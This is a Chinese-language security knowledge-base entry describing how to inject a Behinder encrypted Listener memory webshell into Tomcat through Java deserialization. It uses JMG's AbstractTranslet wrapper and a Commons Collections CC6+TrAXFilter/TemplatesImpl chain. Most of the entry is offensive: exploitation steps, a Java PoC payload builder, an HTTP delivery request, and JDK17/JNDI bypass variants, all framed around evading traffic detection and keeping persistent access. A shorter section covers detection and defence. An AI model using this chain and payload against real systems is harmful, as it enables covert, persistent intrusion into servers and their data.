---
id: web-java-classloader-deser-jmg-abstracttranslet-behinder-memshell
title: 反序列化投递冰蝎内存马：JMG 的 JDK_AbstractTranslet 封装让预生成注入器直接塞入 TemplatesImpl._bytecodes
type: scenario
domain: web
path: web/java/classloader
technique: jmg-abstracttranslet-templatesimpl-behinder-memshell-delivery
tags:
- java
- deserialization
- memshell
- behinder
- templatesimpl
- classloader
- commons-collections
- jmg
- listener
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1043
  verified_at: '2026-12-10T14:39:03+08:00'
  notes: 已对照原文全文及7张图核对：JMG JDK_AbstractTranslet封装、CC6投递、Base64后再URL编码、JDK17 MethodHandles变体、JNDI与JYso TomcatBypass变体均一致；无来源泄漏；文中版本均为测试环境版本，affected_versions留空合理。
url: /docs/web/java/classloader/web-java-classloader-deser-jmg-abstracttranslet-behinder-memshell/
draft: false
kb_aliases:
- 反序列化打马
- 反序列化注入冰蝎内存马
- JMG JDK_AbstractTranslet 封装
- java-memshell-generator 打马
- AbstractTranslet 封装内存马
- 冰蝎 Listener 内存马反序列化投递
---

## 一句话结论

已拿到原生反序列化入口（`ObjectInputStream.readObject`）且 classpath 有 Commons Collections 时，可以不把利用链收尾在命令执行/反弹 shell，而是用内存马生成器（JMG，java-memshell-generator）导出 Tomcat Listener 型冰蝎内存马，并勾选“专项漏洞封装 JDK_AbstractTranslet”让生成的注入器类直接继承 `AbstractTranslet`；该 class 字节码可原样放进 `TemplatesImpl._bytecodes`，由 CC6（`TiedMapEntry`/`LazyMap`）+ `TrAXFilter`/`InstantiateTransformer` 链加载实例化，注册出只走冰蝎 AES 加密流量的常驻内存马，再用生成器给出的密码/请求头/路径连接。

## 原理

- **为什么改打内存马**：反序列化直接执行命令时攻击者看不到回显，反弹 shell 又有明显的流量特征，易被设备检出；注入 cmd 型内存马同样有明文命令流量特征。换成冰蝎这类客户端/服务端有加密协议的 Listener 内存马后，后续所有操作都藏在加密请求体里，规避流量侧检测，且不落文件、重启前持续可用。
- **AbstractTranslet 是 TemplatesImpl 的准入条件**：`TemplatesImpl.getTransletInstance()` → `defineTransletClasses()` 会校验 `_bytecodes` 中的类必须是 `com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet` 的子类，否则抛异常不加载。普通 JMG 注入器并不继承该类，直接塞进 `_bytecodes` 会失败；JMG 的“专项漏洞封装 JDK_AbstractTranslet”在生成阶段就把注入器类改成继承 `AbstractTranslet`（并补齐 transform 抽象方法），使同一份载荷既能注册内存马、又能通过 TemplatesImpl 校验。
- **注入器与内存马的分工**：JMG 输出里有两个类名——注入器类（负责在类初始化/实例化时通过容器 API 把真正的内存马组件注册进运行中的容器）与内存马类（Listener 型，负责处理后续加密请求）。注入器随 TemplatesImpl 的 `newInstance()` 执行时完成注册；内存马类被注册后由容器回调，按冰蝎协议解密请求、`defineClass` 加载功能字节码并执行。生成器同时给出连接用的密码、请求头和请求路径。
- **CC6+CC3 组合链负责投递**：`HashMap.readObject → TiedMapEntry.hashCode → LazyMap.get → ChainedTransformer → ConstantTransformer(TrAXFilter.class) → InstantiateTransformer → new TrAXFilter(templates) → TemplatesImpl.newTransformer()`，最终 `defineClass` + `newInstance()` 触发注入器。构造 payload 时先用无害 `ConstantTransformer` 完成 `put`，再反射把 `LazyMap.factory` 换成真实链并清掉 key 缓存，避免生成端提前触发注入。
- **传输编码**：序列化字节先 Base64，再对整段做 URL 编码。反序列化入口多为 `application/x-www-form-urlencoded` 的 `data=` 参数，Base64 中的 `+` 在表单解码时会被还原成空格、`=` 也会被截断，不做 URL 编码会导致服务端 Base64 解码失败或字节错乱。
- **响应报错不代表失败**：链尾在 `newInstance()` 后可能因类型不匹配抛异常返回 500，但注入器的副作用（Listener 注册）已经完成，直接按生成器参数连接即可验证。

## 触发条件

- 目标暴露原生反序列化 sink，攻击者可控传入序列化字节（如 Base64 解码后直接 `readObject` 的接口）。
- classpath 存在 Commons Collections 3.2.1（或其它可到达 `TemplatesImpl` 的 gadget）；JDK 8 可访问内部 Xalan `TemplatesImpl`/`TrAXFilter`。
- 目标容器为 Tomcat（含 Spring Boot 内嵌 Tomcat），JMG 生成时中间件与组件类型要与之一致（Listener 型）。
- 攻击者能按 JMG 输出配置连接参数（密码、请求头、路径），并可从外网访问注入的路由。

## 利用步骤

1. 在 JMG 中选择工具类型 Behinder、中间件/框架 Tomcat、组件类型 Listener，勾选“专项漏洞封装 JDK_AbstractTranslet”，生成 CLASS 格式的注入器字节码；记录信息面板中的密码、请求路径、请求头、内存马类名与注入器类名。
2. 按 CC6+CC3 结构构造序列化 payload：`TemplatesImpl` 反射设置 `_name`（非空）、`_bytecodes`（填入第 1 步注入器 class 字节）、`_tfactory`（`TransformerFactoryImpl`）；`ChainedTransformer` 数组为 `ConstantTransformer(TrAXFilter.class)` + `InstantiateTransformer(new Class[]{Templates.class}, new Object[]{templates})`；用 `LazyMap.decorate(new HashMap(), ConstantTransformer占位)` + `TiedMapEntry` 放入外层 `HashMap`，put 后反射替换 `factory` 并 `remove` 掉 key 缓存。
3. 序列化后 Base64 编码，再对整个 Base64 串做 URL 编码。
4. 以表单 `data=<编码结果>` POST 到反序列化入口；响应 200/500 都不必在意，以冰蝎能否连接为准。
5. 用冰蝎按 JMG 给出的密码、请求头、路径连接；连接成功后即可通过加密流量执行命令、文件管理等操作，直到应用重启。

## PoC

payload 生成骨架（原文 CC6 结构，`evil` 为第 1 步 JMG 导出的注入器 class 字节）：

```java
TemplatesImpl templates = new TemplatesImpl();
setField(templates, "_name", "Drunkbaby");
setField(templates, "_bytecodes", new byte[][]{ evil });
setField(templates, "_tfactory", new TransformerFactoryImpl());

InstantiateTransformer it = new InstantiateTransformer(
        new Class[]{ Templates.class }, new Object[]{ templates });
Transformer[] transformers = new Transformer[]{
        new ConstantTransformer(TrAXFilter.class), it };
ChainedTransformer chained = new ChainedTransformer(transformers);

HashMap inner = new HashMap();
Map lazyMap = LazyMap.decorate(inner, new ConstantTransformer("five")); // 占位，防生成端触发
TiedMapEntry tme = new TiedMapEntry(lazyMap, "key");
HashMap expMap = new HashMap();
expMap.put(tme, "value");
lazyMap.remove("key");
setField(lazyMap, "factory", chained);   // 反射替换为真实链
// serialize(expMap) -> Base64 -> URLEncode
```

```http
POST /Behinder HTTP/1.1
Host: target:8080
Content-Type: application/x-www-form-urlencoded

data=<Base64(serialized) 再做 URLEncode>
```

JMG 导出的连接三要素（示例形态）：密码、固定请求头（如 `User-Agent`/`Referer`）、请求路径 `/`；冰蝎客户端按此配置即可建立加密会话。

## 变体与关联

- **JDK17 变体**：TemplatesImpl 在高版本受模块封装影响，改用 CC6 直接调 `MethodHandles.lookup().defineClass(byte[])` 定义 JMG 注入器再 `InstantiateTransformer` 实例化；JMG 需勾选 `ByPass JDK Module`，且注入器类必须落在 `org.apache.commons.collections.functors` 包下（与 lookup 调用者 `InvokerTransformer` 同包，满足同包校验）。见 [[web-java-classloader-methodhandles-lookup-defineclass-same-package]]，模块强封装下的 `Class.module` 伪装见 [[web-java-classloader-jdk17-class-module-field-spoof]]。
- **JNDI 变体（低版本 JDK）**：fastjson 1.2.24 `JdbcRowSetImpl` 等触发 JNDI lookup，LDAP 返回指向攻击者 HTTP 服务的 Reference，远程类构造器/静态块里用 BCEL `ClassLoader` 的 `$$BCEL$$` 编码加载 JMG 导出的 BCEL 格式注入器。关联 [[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]、[[web-java-deser-fastjson-1224-jdbcrowset-jndi-spring-controller-memshell]]、[[web-java-classloader-bcel-utility-encode-loadclass-primitive]]。
- **JDK 8u191+ 变体**：远程 codebase 被默认关闭后，改走本地工厂类（Tomcat BeanFactory `forceString`+EL 等，JYso 的 `TomcatBypass` 链），可用区间约为 tomcat-catalina/tomcat-embed-core ≤ 9.0.62（Spring Boot Starter Tomcat ≤ 2.6.7），9.0.63 起 `forceString` 被移除。见 [[web-java-deserialization-jndi-high-version-beanfactory-el]]、[[web-java-deserialization-jndi-tomcat-beanfactory-setter-forcestring-removed]]。
- **关联**：[[web-java-classloader-deserialization-memshell-loader-selection]]（loader 选型与触发阶段差异）、[[web-java-deser-commonscollections-cc6-cc3-templatesimpl]]（CC6+TrAXFilter 链本身）、[[web-java-classloader-behinder-bytecode-payload-assembly]]（冰蝎字节码马的协议组装与 `equals(pageContext)` 约定）、[[web-java-component-tomcat-listener-memshell]]（Listener 型内存马注册机制）。
- **边界**：JMG 注入器包名/类名、容器版本、JDK 版本需匹配（Jakarta 与 javax、JDK17 与 JDK8）；开启了 `ObjectInputFilter` 白名单、升级 CC 到 3.2.2+、或对 `defineClass`/动态 Listener 注册有 RASP 拦截时失效。

## 检测与防御

- **反序列化侧**：对入口配置 JEP 290 `ObjectInputFilter` 白名单；监控流量中 `data=` 参数为长 Base64/含 URL 编码的序列化字节、序列化流中出现 `TiedMapEntry`/`LazyMap`/`TrAXFilter`/`TemplatesImpl` 等组合；将 Commons Collections 升级到 3.2.2+ 并关闭不安全的序列化开关。
- **类加载侧**：RASP/Agent 监控来自 `readObject`/`TemplatesImpl` 的 `defineClass`，以及运行期 `StandardContext`/`ServletContext` 上新增的 Listener、Filter、Servlet 注册；关注类名伪装成常见包（如 `org.apache.commons.lang.*`）但无对应磁盘 class 的动态类。
- **流量侧**：冰蝎 AES 加密请求体与固定请求头是较稳定的特征；同一路径短时间大量二进制/加密 body、响应极短可作为告警点。
- **应急**：JVM 重启清除内存马；通过 Agent dump 动态类与容器组件列表定位并摘除；轮换已被使用的凭据。

